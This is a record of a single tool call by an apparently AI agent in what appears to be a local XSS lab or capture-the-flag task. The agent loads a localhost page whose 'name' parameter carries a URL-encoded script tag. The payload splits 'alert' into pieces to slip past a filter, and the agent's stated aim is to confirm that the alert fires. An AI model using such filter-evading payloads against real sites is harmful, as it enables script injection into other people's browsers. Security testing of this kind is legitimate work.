# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用真实浏览器加载注入地址，确认 alert('XSS') 实际执行","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":25,"url":"http://127.0.0.1:32982/page?name=%3Cscript%3Ewindow%5B%27al%27%2B%27ert%27%5D%28%27XSS%27%29%3C%2Fscript%3E"},"identifier":"browser_verify_xss_alert"}
```

